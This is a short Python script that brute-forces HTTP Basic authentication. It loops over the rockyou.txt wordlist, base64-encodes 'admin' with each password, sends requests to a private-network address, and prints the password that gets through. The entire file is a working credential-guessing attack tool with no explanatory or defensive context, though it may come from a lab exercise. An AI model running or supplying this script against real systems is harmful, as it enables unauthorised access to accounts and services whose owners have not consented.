import base64
import requests

#config
passlist = "/usr/share/wordlists/rockyou.txt"
url = "http://192.168.217.201/"
negative_response_text = "unauthorized"
username = "admin"

headers = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

with open(passlist, "r", encoding="latin-1") as f:
    for line in f:
        password = line.strip()

        credentials = f"{username}:{password}"
        encoded_credentials = base64.b64encode(credentials.encode()).decode()

        headers["Authorization"] = f"Basic {encoded_credentials}"

        response = requests.get(url, headers=headers)

        if response.status_code == 200 and negative_response_text not in response.text.lower():
            print(f"[+] Found password: {password}")
            break
        else:
            print(f"[-] Tried password: {password}")

